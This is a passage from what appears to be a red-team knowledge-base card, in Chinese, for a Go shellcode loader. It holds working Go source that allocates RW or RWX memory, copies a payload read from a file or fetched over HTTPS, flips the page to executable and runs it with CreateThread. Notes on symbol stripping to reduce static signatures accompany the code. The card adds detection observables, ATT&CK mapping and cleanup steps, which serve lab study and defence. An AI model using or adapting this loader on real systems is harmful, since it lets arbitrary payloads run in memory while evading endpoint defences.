	// 参数：lpThreadAttributes=NULL（默认安全属性、不可继承）、dwStackSize=0（默认栈）、
	// lpStartAddress=可执行页地址、lpParameter=NULL、dwCreationFlags=0（立即运行）、
	// lpThreadId=NULL（不需要线程 ID）。r1 为 HANDLE，失败为 0；err 可能含陈旧 LastError。
	handle, _, _ := syscall.Syscall6(a.createThread.Addr(), 6, 0, 0, startAddr, 0, 0, 0) // Addr() 返回已解析地址，6 为参数个数
	if handle == 0 { return 0, syscall.GetLastError() } // 失败立刻取 last-error
	return handle, 0 // 返回线程句柄供 WaitForSingleObject/GetExitCodeThread/CloseHandle 使用
}
// wait：无限等待线程句柄发信号。输入 handle，返回 (等待状态, syscall.Errno)；
// 状态为 waitFailed 时立刻取 GetLastError()，否则 errno 为 0；Go 运行时在 Syscall 期间锁定当前 OS 线程。
func (a *win32API) wait(handle uintptr) (uint32, syscall.Errno) {
	r1, _, _ := a.waitForSingleObject.Call(handle, infinite) // INFINITE 阻塞当前 OS 线程直到线程退出
	if uint32(r1) == waitFailed { return uint32(r1), syscall.GetLastError() } // WAIT_FAILED 立刻取 last-error
	return uint32(r1), 0 // 正常返回 WAIT_OBJECT_0
}
// exitCode：读取已退出线程的 32 位退出码。输入 handle，返回 (退出码, syscall.Errno)；
// r1==0 时立刻取 GetLastError()，否则返回 LPDWORD 输出值，供日志 msg 记录而不改变主退出码。
func (a *win32API) exitCode(handle uintptr) (uint32, syscall.Errno) {
	var code uint32 // LPDWORD 输出线程 32 位退出码
	r1, _, _ := a.getExitCodeThread.Call(handle, uintptr(unsafe.Pointer(&code))) // 传入局部 uint32 地址接收退出码
	if r1 == 0 { return 0, syscall.GetLastError() } // 失败立刻取 last-error
	return code, 0 // 返回线程退出码
}
// free：按 MEM_RELEASE 整体释放 VirtualAlloc 分配的私有页。输入 addr，
// 返回 0 表示成功，失败返回立刻读取的 GetLastError()；MEM_RELEASE 要求 dwSize 为 0。
func (a *win32API) free(addr uintptr) syscall.Errno {
	r1, _, _ := a.virtualFree.Call(addr, 0, memRelease) // MEM_RELEASE 要求 dwSize=0
	if r1 == 0 { return syscall.GetLastError() } // 失败立刻取 last-error
	return 0 // 页释放完成
}
// close：关闭线程句柄。输入 handle，返回 0 表示成功，失败返回立刻读取的 GetLastError()。
func (a *win32API) close(handle uintptr) syscall.Errno {
	r1, _, _ := a.closeHandle.Call(handle) // 释放句柄表项，之后不可再用于等待或读退出码
	if r1 == 0 { return syscall.GetLastError() } // 失败立刻取 last-error
	return 0 // 句柄关闭完成
}

// win32ExitCode：把 Win32 错误码映射到 D02 第 5.1 节退出码与短码。
// 输入 e，返回 (rc, 短码)：5/6 → (4,"E_PERM")，87 → (1,"E_ARG")，其余 → (2,"E_INTERNAL")。
func win32ExitCode(e syscall.Errno) (int, string) {
	switch uint32(e) {
	case 5, 6: return 4, "E_PERM" // ERROR_ACCESS_DENIED, ERROR_INVALID_HANDLE
	case 87: return 1, "E_ARG"    // ERROR_INVALID_PARAMETER
	default: return 2, "E_INTERNAL" // 如 ERROR_NOT_ENOUGH_MEMORY(8)、ERROR_COMMITMENT_LIMIT(1455)
	}
}

// zeroBytes：清零 Go 堆中的输入副本，避免测试桩字节长期滞留在堆上；
// 输入 b，原地逐字节写 0，runtime.KeepAlive 阻止编译器把清零优化掉，无返回值。
func zeroBytes(b []byte) { for i := range b { b[i] = 0 }; runtime.KeepAlive(b) }

// zeroUintptrMem：清零 VirtualAlloc 返回的页；地址来自系统调用而非 Go 堆，在 VirtualFree 前有效且不被 GC 移动。
// 输入 addr 与 size，任一为 0 时直接返回；通过 unsafe.Slice 视作 []byte 后清零并 KeepAlive。
func zeroUintptrMem(addr, size uintptr) {
	if addr == 0 || size == 0 { return } // 空地址或零长度无需处理
	region := unsafe.Slice((*byte)(unsafe.Pointer(addr)), size) // 仅视图转换，不分配新内存
	for i := range region { region[i] = 0 } // RX 页须先改回 RW 才能安全写入
	runtime.KeepAlive(region) // 保证清零指令不被优化消除
}

// runSelftest：--selftest 的只读校验流程，校验配置、输入可达性与长度/摘要，不执行载荷、不调用 Win32 API。
// 输入 c（已合并配置）与 lg（已建日志器），返回 0 表示通过；输入失败原样透传其 rc（1/2/3/4）；
// 仅产生 selftest.input 与 selftest.digest 事件，摘要按 D02 第 4.3 节只记录 SHA-256 前 8 位，
// 结束前清零输入缓冲，不分配可执行页也不创建线程。
func runSelftest(c *config, lg *logger) int {
	start := time.Now() // 记录只读校验起始时刻用于 duration_ms
	res := readShellcodeFile(c.shellcodeFile) // 默认从本地自备测试桩读取
	if c.source == "http" { res = fetchShellcode(c.shellcodeURL) } // HTTP 来源改走回环 TLS 读取
	if res.rc != 0 { lg.fail("selftest.input", res.rc, "read-only input validation failed", res.errText, res.remoteAddr); return res.rc } // 失败写 ERROR 并透传退出码
	sum := sha256.Sum256(res.data) // 仅在内存中计算摘要，不打印载荷内容
	lg.emit("INFO", "selftest.input", 0, "read-only input validation passed; no memory allocation or thread created",
		"", res.remoteAddr, intPtr(len(res.data)), durPtr(time.Since(start))) // 记录长度与耗时，remoteAddr 只含 IP:端口
	lg.info("selftest.digest", "sha256[0:8]="+hex.EncodeToString(sum[:4]), nil, nil) // D02 第 4.3 节：只记前 8 位
	zeroBytes(res.data) // 清零堆内输入副本后退出
	return 0 // 只读自检通过
}
```
条件：见卡头前提；本段另需目标 `kernel32.dll` 提供八个导出；`runSelftest` 的输入来自文件或 `<SHELLCODE_URL>` 且仅为自备无害测试桩，全程不调用 Win32 内存/线程 API。
检测/噪声：`CreateThread` 为本进程内线程，通常不产生 Sysmon 8，但内核 ETW-TI/Kernel-Process 可观测到线程创建；`--selftest` 无执行页与线程事件，只读输入并输出 `selftest.input`/`selftest.digest` 日志。

### 9. Win32 执行链路与清理守卫

本段实现 `execute`：用 `defer` 按「关线程句柄 → `rw-rx` 改回 RW 并清零页 → `VirtualFree(MEM_RELEASE)` → 清零堆输入」顺序清理；随后按 `VirtualAlloc(RW 或 RWX)` → 复制并清零堆副本 → `VirtualProtect(RX)`（仅 `rw-rx`）→ `FlushInstructionCache` → `syscall.Syscall6` 调用 `CreateThread` → `WaitForSingleObject(INFINITE)` → `GetExitCodeThread` 串联主链。Win32 失败经 `win32Fail` 归类退出码 4/1/2 并记 ERROR 日志；`defer` 中的清理失败只记 WARN，不覆盖主退出码。

```go
// GoShellcode加载器.go 第 9/10 段：Win32 执行链路与清理守卫
// execute：执行 Win32 调用链；defer 按「关句柄 → 恢复 RW 并清零页 → VirtualFree → 清零输入」清理。
// 输入 c（模式决定 RW→RX 或 RWX）、api（已解析导出）、payload（自备测试桩）与 lg；
// 返回 0 表示线程以 WAIT_OBJECT_0 正常退出，Win32 失败按 win32ExitCode 返回 4/1/2，
// 非预期等待状态返回 2；清理失败的 WARN 不覆盖已确定的主退出码。
func execute(c *config, api *win32API, payload []byte, lg *logger) int {
	start, allocSize := time.Now(), uintptr(len(payload)) // 保存起始时刻与按页粒度生效的分配长度
	var base, threadHandle uintptr // base 为执行页基址，threadHandle 为线程句柄；二者在 defer 中按非零判断清理
	win32Fail := func(event, op string, e syscall.Errno) int { // 统一失败出口：先映射 rc 与短码，再写 ERROR 日志
		rc, code := win32ExitCode(e) // 5/6→E_PERM(4)、87→E_ARG(1)、其余→E_INTERNAL(2)
		lg.fail(event, rc, op+" failed", fmt.Sprintf("%s: Win32=%d", code, uint32(e)), "") // err 含短码与原始 Win32 码
		return rc // 返回给调用方直接 return，清理由 defer 完成
	}
	defer func() { // 无论成功或哪一步失败都执行，严格按逆序释放资源
		if threadHandle != 0 { // 建线程成功后才有关闭需求
			if e := api.close(threadHandle); e != 0 { lg.warn("handle.close", "CloseHandle failed", fmt.Sprintf("Win32=%d", uint32(e))) } // 关句柄失败只记 WARN
		}
		if base != 0 { // 分配成功后才需要恢复保护、清零与释放
			if c.mode == "rw-rx" { _, _ = api.protect(base, allocSize, pageReadWrite) } // RX 页不可写，先改回 RW
			zeroUintptrMem(base, allocSize) // 清零页内测试桩字节，再释放
			if e := api.free(base); e != 0 { lg.warn("mem.free", "VirtualFree failed", fmt.Sprintf("Win32=%d", uint32(e))) } // 释放失败只记 WARN
		}
		zeroBytes(payload) // 再次清零 Go 堆副本（成功路径已在复制后清零，此处兜底失败路径）
		lg.info("mem.cleanup", "thread handle closed, executable page zeroed and released", nil, durPtr(time.Since(start))) // 记录清理完成与总耗时
	}()

	// 1. 分配私有页：rw-rx 先 RW，rwx 直接 RWX。
	initialProtect, allocEvent := uintptr(pageReadWrite), "mem.alloc.rw" // 默认 RW 页与对应事件名
	if c.mode == "rwx" { initialProtect, allocEvent = pageExecuteReadWrite, "mem.alloc.rwx" } // RWX 模式跳过后续 VirtualProtect
	var errno syscall.Errno
	base, errno = api.alloc(allocSize, initialProtect) // 提交至少一页私有内存（页粒度 ≥4 KiB）
	if base == 0 { return win32Fail("mem.alloc", "VirtualAlloc", errno) } // 分配失败：ACG/HVCI 或内存不足等按映射退出
	lg.emit("INFO", allocEvent, 0, "private memory committed", "", "", intPtr(len(payload)), nil) // 记录分配字节数与模式事件名

	// 2. 复制测试桩到目标页，随后清零 Go 堆中的输入副本。
	copy(unsafe.Slice((*byte)(unsafe.Pointer(base)), allocSize), payload) // 把测试桩字节写入刚提交的私有页
	zeroBytes(payload) // 复制完成即清零堆副本，缩短字节驻留时间

	if c.mode == "rwx" {
		if errno = api.flush(base, allocSize); errno != 0 { return win32Fail("mem.flush", "FlushInstructionCache", errno) } // RWX 模式复制后只刷指令缓存
		lg.emit("INFO", "mem.copy", 0, "shellcode copied into RWX private page", "", "", intPtr(len(payload)), nil) // 记录 RWX 复制完成
	} else {
		// RW→RX：VirtualProtect 以页粒度把 PAGE_READWRITE 翻转为 PAGE_EXECUTE_READ。
		if _, errno = api.protect(base, allocSize, pageExecuteRead); errno != 0 {
			return win32Fail("mem.protect", "VirtualProtect(PAGE_EXECUTE_READ)", errno) // 改保护失败按 Win32 码归类
		}
		if errno = api.flush(base, allocSize); errno != 0 { return win32Fail("mem.flush", "FlushInstructionCache", errno) } // 写入代码后的契约步骤
		lg.emit("INFO", "mem.protect.rx", 0, "page protection changed RW -> RX", "", "", intPtr(len(payload)), nil) // 记录降权完成
	}

	// 3. 创建本进程内线程；syscall.Syscall6 阻塞期间 Go 运行时锁定当前 OS 线程。
	threadHandle, errno = api.createThread(base) // 入口地址为执行页起始，参数与安全属性均为默认
	if threadHandle == 0 { return win32Fail("thread.create", "CreateThread", errno) } // 建线程失败立刻按映射返回
	lg.info("thread.create", "local thread created at committed page", nil, nil) // 记录本地线程创建成功

	// 4. 等待载荷线程退出；必须在此返回后才清零并释放内存，否则产生 use-after-free。
	status, errno := api.wait(threadHandle) // INFINITE 等待；期间占用一条 OS 线程，不可并发大量调用
	if status == waitFailed { return win32Fail("thread.wait", "WaitForSingleObject", errno) } // 等待失败按 Win32 码归类
	if status != waitObject0 { // INFINITE 下正常不会触发；保留分支便于后续调整等待策略
		lg.fail("thread.wait", 2, "unexpected wait status", fmt.Sprintf("E_TIMEOUT: status=0x%x", status), "") // 非常规状态记 ERROR，仍按 2 返回
		return 2
	}
	msg := "shellcode thread exited (WAIT_OBJECT_0)" // 默认成功消息
	if exitCode, e := api.exitCode(threadHandle); e == 0 {
		msg = fmt.Sprintf("shellcode thread exited (WAIT_OBJECT_0, thread exit code=%d)", exitCode) // 退出码只写进 msg，非 0 不改主 rc
	}
	lg.emit("INFO", "thread.wait", 0, msg, "", "", nil, durPtr(time.Since(start))) // 记录等待结果与耗时，随后 defer 统一清理
	return 0 // 链路成功，主退出码 0（E_OK）
}
```
条件：见卡头前提；本段另需 ACG/HVCI 与 EDR 策略允许当前进程提交并执行私有页及创建本地线程；`--mode rwx` 会同时赋予写与执行权限，仅用于自解码测试桩。
检测/噪声：私有 `MEM_PRIVATE` 页由 RW→RX 或直接 RWX，可被 `VirtualQuery`/VAD 与 `malfind` 观测；本进程内 `CreateThread` 通常不触发 Sysmon 8，但内核 ETW-TI/Kernel-Process 可覆盖，清理步骤输出 `mem.cleanup` 日志。

### 10. 用法打印、总控 run 与程序入口 main

本段给出 `printUsage`、`run` 与 `main`：`run` 先解析配置、建日志器并处理 `--help`，再按 `source` 读取测试桩、计算长度与 SHA-256 前 8 位、解析 `kernel32.dll` 导出并分派给 `execute`；解析导出失败时清零输入缓冲并返回 `E_NOT_FOUND`(1)。`main` 以 `os.Exit(run(os.Args[1:]))` 把总控退出码透传给进程，不额外吞掉或改写结果。

```go
// GoShellcode加载器.go 第 10/10 段：用法打印、总控 run 与程序入口 main
// printUsage：向 stderr 打印选项用法与靶场边界提示，无输入、无返回值；
// 仅由 --help 分支调用，不读取配置、不读输入、不解析 Win32 导出。
func printUsage() {
	_, _ = fmt.Fprint(os.Stderr, "R-C2X-42 Go Shellcode loader (isolated lab only)\n"+
		"  --config <path> --log-level <DEBUG|INFO|WARN|ERROR> --log-file <path>\n"+
		"  --source <file|http> --mode <rw-rx|rwx> --shellcode-file <path>\n"+
		"  --shellcode-url <https-lab-url> --selftest --help\n")
}

// run：总控流程，输入 os.Args[1:]，返回 D02 退出码 0–4。
// 顺序为配置解析 → 日志器创建 → --help → 配置合并/未知字段告警 → --selftest 分派 →
// 输入读取与摘要 → Win32 导出解析 → execute；配置/日志打开/输入/导出失败均提前返回对应退出码，
// 成功路径与 Win32 失败码由 execute 原样返回，defer lg.close 保证日志文件句柄关闭。
func run(args []string) int {
	c, rc, errText := parseConfig(args) // 四层配置合并与校验，失败时 c 为 nil
	if c == nil { (&logger{}).fail("config.parse", rc, "configuration rejected", errText, ""); return rc } // 用零值 logger 输出 config.parse 并透传退出码
	lg, err := newLogger(c.logLevel, c.logFile) // 按级别与可选文件路径建立日志器
	if err != nil {
		(&logger{}).fail("log.open", 4, "cannot open log file", "E_PERM: "+oneLine(err.Error(), 200), "") // 日志文件打不开只归 E_PERM(4)
		return 4
	}
	defer lg.close() // 函数返回前关闭 <LOG_FILE>
	if c.help { printUsage(); return 0 } // --help 打印用法后直接成功退出
	lg.info("config.merged", "configuration merged: cli > env > json > default", nil, nil) // 记录合并完成，不打印配置原文
	if c.unknownFields > 0 {
		lg.warn("config.unknown_fields", fmt.Sprintf("config JSON contains %d unknown field(s); ignored", c.unknownFields), "") // 只报数量，不打印字段名与值
	}
	if c.selftest { return runSelftest(c, lg) } // 只读自检分派：不进入 Win32 路径

	start := time.Now() // 记录输入读取耗时
	res := readShellcodeFile(c.shellcodeFile) // 默认读取本地自备测试桩
	if c.source == "http" { res = fetchShellcode(c.shellcodeURL) } // HTTP 来源改走回环 TLS 端点
	if res.rc != 0 { lg.fail("bytes.read", res.rc, "read shellcode input failed", res.errText, res.remoteAddr); return res.rc } // 读取失败写 ERROR 并透传退出码
	sum := sha256.Sum256(res.data) // 计算摘要，仅取前 8 位十六进制记日志
	lg.emit("INFO", "bytes.read", 0, "shellcode bytes read", "", res.remoteAddr, intPtr(len(res.data)), durPtr(time.Since(start))) // 记录字节数与耗时，不写内容
	lg.emit("INFO", "bytes.digest", 0, "sha256[0:8]="+hex.EncodeToString(sum[:4]), "", res.remoteAddr, nil, nil) // D02 第 4.3 节脱敏摘要
	api, err := loadWin32API() // 非 --selftest 路径才解析 kernel32.dll 导出
	if err != nil {
		zeroBytes(res.data) // 解析失败也清零已读入的测试桩副本
		lg.fail("api.resolve", 1, "kernel32.dll export resolve failed", "E_NOT_FOUND: "+oneLine(err.Error(), 200), "") // 导出缺失归 E_NOT_FOUND(1)
		return 1
	}
	return execute(c, api, res.data, lg) // 把输入所有权交给执行链路，由其 defer 完成清理
}

// main：程序入口，把 run 的返回值原样作为进程退出码，保证日志 rc 与进程退出码一致。
// 输入 os.Args[1:]，无返回值；不在 main 中做配置或资源清理，全部由 run 统一管理。
func main() { os.Exit(run(os.Args[1:])) }
```
条件：见卡头前提；本段另需 `stderr` 可写以输出帮助与日志，正式执行前 `kernel32.dll` 八个导出均可解析；`--selftest` 分支不触发导出解析。
检测/噪声：进程启动产生 Sysmon 1/4688（含 `CommandLine`）；`config.merged`、`bytes.read`、`bytes.digest` 与 `mem.cleanup` 为本程序日志，可与内存页及线程创建观测对齐，`--help` 与参数错误分支不创建线程或分配执行页。

## 预期行为与失败分支

- 默认模式（`--source file --mode rw-rx`）：四层合并成功 → 读到 1 B–16 MiB 测试桩 → `VirtualAlloc(PAGE_READWRITE)` → 复制并清零堆内副本 → `VirtualProtect(PAGE_EXECUTE_READ)` → `FlushInstructionCache` → `syscall.Syscall6` 调用 `CreateThread` → `WaitForSingleObject(INFINITE)` 返回 `WAIT_OBJECT_0` → `GetExitCodeThread` 记录退出码 → `defer` 改回 RW、清零、释放并关句柄，退出 0（`E_OK`）。日志顺序：`config.merged`、`bytes.read`、`bytes.digest`、`mem.alloc.rw`、`mem.protect.rx`、`thread.create`、`thread.wait`、`mem.cleanup`。
- RWX 模式（`--mode rwx`）：分配 `PAGE_EXECUTE_READWRITE`，跳过 `VirtualProtect`，复制后 `FlushInstructionCache`，日志出现 `mem.alloc.rwx`、`mem.copy` 而无 `mem.protect.rx`。页同时可读、写、执行，适用于自解码测试桩；检测面更显著。
- `--selftest`：记录 `config.merged`、`selftest.input`、`selftest.digest`，不出现 `mem.alloc.*`、`thread.create`、`thread.wait`；输入不存在、为空、>16 MiB 或 TLS 校验失败时返回对应退出码，不调用 Win32 API。
- 配置错误（未知参数、缺值、位置参数、枚举非法、路径 >260 字符、`..` 越界、`--source http` 缺 URL 或 URL 非 HTTPS/非回环私网/带 query 或 userinfo、显式 `--config` 不存在）：退出 1（`E_ARG` / `E_NOT_FOUND`），不读取输入、不解析 Win32 导出。
- JSON 错误（语法错误、UTF-8 BOM、非法 UTF-8、重复键、顶层非对象、已知字段非字符串、文件 >1 MiB）：退出 3（`E_JSON` / `E_VERIFY`）；未知字段只累计数量并在 `WARN` 记一次。
- 输入错误（`<SHELLCODE_FILE>` 不存在、空文件、>16 MiB、目录路径）：退出 1（`E_NOT_FOUND` / `E_ARG`）；读权限被拒退出 4（`E_PERM`）。HTTPS 连接被拒/DNS 失败/重置退出 2（`E_NET`），超时退出 2（`E_TIMEOUT`），证书不受信任/主机名不匹配/非 200/重定向退出 3（`E_VERIFY`）。
- Win32 失败：`VirtualAlloc`/`VirtualProtect`/`CreateThread` 返回 0 或 `WaitForSingleObject` 返回 `WAIT_FAILED` 时，立刻取 `GetLastError()`，按 5/6 → 4（`E_PERM`）、87 → 1（`E_ARG`）、其余 → 2（`E_INTERNAL`）映射。常见诱因包括 ACG/HVCI 阻止可执行私有页、地址空间不足、CFG 或 EDR 拦截线程创建、测试桩触发异常终止线程。`GetExitCodeThread` 的线程退出码非 0 只写进 `msg`，不改加载器 `rc`。
- 清理失败：`CloseHandle`/`VirtualFree` 在 `defer` 中失败只记 `WARN`（`handle.close`/`mem.free`），不覆盖已确定的主退出码；写 `<LOG_FILE>` 失败同样只记 `WARN` 到 stderr，主退出码不变。

## 对应检测观测

证据等级：Sysmon 事件号与字段、内存取证插件方向为 **[来源报告]**（见库内 [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md) 2.2 节、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1、5 节与 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)）；Go 二进制静态特征与加载器运行期事件的具体组合为 **[预期推理]**，本卡未实机采集。

| 观测面 | 具体事件与字段 | 覆盖条件与盲区 |
| --- | --- | --- |
| Go 编译器产物静态特征 | PE32+ 体积通常 ≥1.5–2 MiB（`CGO_ENABLED=0` 静态运行时）；`.rdata` 中 `go1.xx` 版本串、`runtime.` 字符串与 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`WaitForSingleObject`/`VirtualFree` 明文 API 串；导入表以 `kernel32.dll`/`ntdll.dll` 运行时导入为主（`LoadLibraryExW`、`GetProcAddress` 等），与体积相比维度偏少；`go version -m <exe>` 可读构建 ID 与模块信息（`-ldflags "-buildid="` 后应为空或缺失）；纯 Go 构建通常无 CodeView PDB 路径，CGO/外部链接器路径需单独核对 | `-s -w -buildid= -trimpath` 会去掉符号、DWARF、构建 ID 与源码绝对路径，但运行时字符串与体积特征仍在；构建 ID 在 PE 中的具体节/资源形式、准确体积与节区清单随 Go 版本变化，**写卡时回填** |
| Sysmon 1 / Security 4688 | `EventID 1` `ProcessCreate`：`Image`、`CommandLine`（含 `--shellcode-file`/`--source`/`--mode`/`--config`）、`ParentImage`、`User`、`Hashes`、`ProcessGuid`、`RuleName`；Windows 安全日志 4688 在启用命令行审核时提供同名进程创建视角 | 需 Sysmon 1 规则启用且 4688 命令行审核开启；只覆盖进程启动，不反映进程内内存页变化；`CommandLine` 不含载荷内容 |
| Sysmon 8 / 10 的适用边界 | `EventID 8` `CreateRemoteThread` 含 `SourceImage`、`TargetImage`、`StartAddress`、`StartModule`；`EventID 10` `ProcessAccess` 含 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`。**本卡在自身进程内调用 `CreateThread` 与 `VirtualAlloc`/`VirtualProtect`，不打开其他进程句柄，因此预期不产生 Sysmon 8 与 Sysmon 10**；两者主要覆盖把本链改成跨进程注入的变体，或外部采集器/检测工具访问该进程时产生的事件 | 见 [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md) 2.2 节对「本地 `CreateThread` 不产生远程线程事件、同进程操作不触发 ProcessAccess」的说明；不能以「无 8/10」判定无执行 |
| 可执行页分布、导入表与 VAD | 进程私有提交页 `MEM_PRIVATE` 由 `PAGE_READWRITE` 翻为 `PAGE_EXECUTE_READ`（或初始即 `PAGE_EXECUTE_READWRITE`），大小按页粒度 ≥4 KiB；`VirtualQuery` / Volatility `vadinfo`、`malfind`、`ldrmodules` 可对照非映像支持的可执行 VAD、与 PEB 加载列表/磁盘映像的不一致；Sysmon 7 预期**无**指向测试桩的 `ImageLoad`；PE 导入表项数偏少而 `.rdata` 含延迟解析的 Win32 API 名称属非典型编译器组合 | `malfind` 依赖页内容与反汇编特征，3 字节 `31 C0 C3` 桩可能被阈值或启发规则忽略；合法 JIT（.NET/Java/浏览器）与 Go 插件运行时也会出现私有可执行页，需结合父进程、命令行与页来源排除；Sysmon 25 不保证覆盖普通私有可执行页 |
| 内核 ETW 与线程创建 | `Microsoft-Windows-Kernel-Process` 的线程创建事件可覆盖本进程内新线程（事件号与字段按目标系统清单核对，**写卡时回填**）；`Microsoft-Windows-Threat-Intelligence`（ETW-TI）在具备特权消费者时可观察 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtCreateThread` 相关内核事件 | ETW-TI 默认不可见，普通 Sysmon/ETW 会话收不到，见 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 5 节；Kernel-Process 需显式订阅 |
| 网络侧（仅 `--source http`） | Sysmon 3 `NetworkConnect`：`Image`、`DestinationIp`、`DestinationPort`；HTTPS 下可见回环/私网 TLS 连接与 SNI，响应体在 TLS 内不可直接匹配；`<SHELLCODE_URL>` 无 query、无重定向、仅 16 MiB 内小响应 | 仅 HTTP 分支触发；TLS 加密后无法从网络日志恢复测试桩内容；`<SHELLCODE_FILE>` 分支无网络事件 |

ATT&CK 归类：`T1620` Reflective Code Loading（将自备代码读入当前进程内存并作为线程入口执行的主技术）、`T1027` Obfuscated Files or Information（`-s -w -buildid= -trimpath` 去除符号/构建 ID/路径与延迟解析 API 名等静态特征收缩方向；本卡未实现加密或编码载荷）。`T1055` Process Injection、`T1106` Native API 仅作 R-C2X-188–190 同族对照，本卡不跨进程，不把 `T1055` 记为本卡主技术。编号与名称仅作出处标注；本卡专属检测规则映射条目**写卡时回填**，不编造已入库规则。

库内相关材料：[T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[AtomicRedTeam T1027](../../AtomicRedTeam/atomics/T1027/T1027.md)、[T1027 混淆与编码载荷测试注释](../../T1027-混淆与编码载荷测试注释.md)、[PE 格式与加载器：检测映射](../../../内存与执行环境/PE格式与加载器/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)。

## 清理与回滚

- 进程内清理由 `execute` 的 `defer` 完成：先 `CloseHandle` 关闭线程句柄；`rw-rx` 模式先 `VirtualProtect` 改回 `PAGE_READWRITE`，清零执行页后 `VirtualFree(addr, 0, MEM_RELEASE)`；清零 Go 堆中的测试桩副本并 `runtime.KeepAlive` 保证清零不被优化掉。`--selftest` 与失败分支同样清零输入缓冲，且不创建线程或分配可执行页。
- 进程退出即释放余下资源。本卡不创建注册表项、服务、计划任务、持久化文件或监听端口，无需对应恢复命令；若按 `构建：` 行在仓库外生成 `.exe` 或样例 `.bin`，仅删除该次产物，不提交二进制。复验方法：目录中无 `.exe`/`.bin` 残留、任务管理器或 `Get-Process` 中无加载器残留、临时 HTTPS 测试端点已关闭。
- 若启用 `<LOG_FILE>`，该文件由用户自建：先确认内容不含真实数据再删除并复验文件不存在；Windows 下日志文件的 ACL 继承自父目录，隔离靶场可用 `icacls <LOG_FILE>` 核对仅当前用户可读写，不满足则先限制权限再运行。`<CONFIG_FILE>` 与自备测试桩为实验输入，删除前备份自有原件，不删库内材料。
- 若为本卡实验单独启用了 Sysmon/ETW 采集会话，实验结束后停止会话并恢复原配置；恢复办法按 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 的基线核验清单执行，最后恢复靶场虚拟机快照。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符四层注入、JSON Lines 日志字段、退出码 0–4 与错误短码、Go 依赖版本基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-42 清单行与 R-C2X-188–190 对照行；[免杀与终端规避代码卡 README](../README.md)：`loader/` 用途与 R-C2X-42 行（按限制只写卡文件，未改 README 与交接表）。
- [内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[PE 格式与加载器：检测映射](../../../内存与执行环境/PE格式与加载器/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)：Sysmon 1/7/8/10/25 字段、ETW-TI 盲区与私有可执行页观测方向。
- [T1620 与 T1106 反射加载与本机 API 执行注释](../../../内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[AtomicRedTeam T1620](../../../内存驻留与进程执行/AtomicRedTeam/atomics/T1620/T1620.md)、[AtomicRedTeam T1027](../../AtomicRedTeam/atomics/T1027/T1027.md)、[T1027 混淆与编码载荷测试注释](../../T1027-混淆与编码载荷测试注释.md)、[虚拟内存与执行权限](../../../../二进制/漏洞利用与开发/Shellcode命令卡/内存保护.md)：ATT&CK 编号与 RW/RWX 页权限对照。

### 出处明细

| 标题 | 发布者 | 原始地址 | 版本 | 取得日期 | 许可 |
| --- | --- | --- | --- | --- | --- |
| Go 文档：syscall 包、`go build` 与 `-ldflags`、`go version -m` | Go 团队 / Google | <https://pkg.go.dev/syscall>、<https://pkg.go.dev/cmd/go> | Go 1.22+（D02 第 8 节基线；2026-12-22 官方核对 go1.27.5、go1.26.12） | 2026-12-22 | BSD-3-Clause（Go 项目；文档与源码以原站声明为准） |
| Windows API 文档：VirtualAlloc、VirtualProtect、FlushInstructionCache、CreateThread、WaitForSingleObject、GetExitCodeThread、VirtualFree、CloseHandle | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/>、<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/>、<https://learn.microsoft.com/en-us/windows/win32/api/handleapi/> | Windows 10/11 x64 对应文档（按目标系统版本核对） | 2026-12-22 | Microsoft 文档 CC BY 4.0（以原站声明为准） |
| Sysmon 事件与字段说明、Sysmon 模块化检测配置 | Microsoft；olafhartong | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon>、<https://github.com/olafhartong/sysmon-modular> | 以库内 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [模块化 Sysmon 检测配置](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md) 归档版本为准 | 2026-12-22 | Sysmon 使用条款；配置仓库 MIT（以原站与库内来源说明为准） |
| MITRE ATT&CK：T1620 Reflective Code Loading、T1027 Obfuscated Files or Information（及家族对照 T1055、T1106） | The MITRE Corporation | <https://attack.mitre.org/techniques/T1620/>、<https://attack.mitre.org/techniques/T1027/>、<https://attack.mitre.org/techniques/T1055/>、<https://attack.mitre.org/techniques/T1106/> | 在线文档，2026-12-22 取得 | 2026-12-22 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Go Shellcode 加载器（本卡） | 本项目（WorkBuddy 补写） | 库内 `知识库/检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md` | R-C2X-D02 口径，卡内 Go 源码为原创 | 2026-12-22 | 项目补写，MIT |

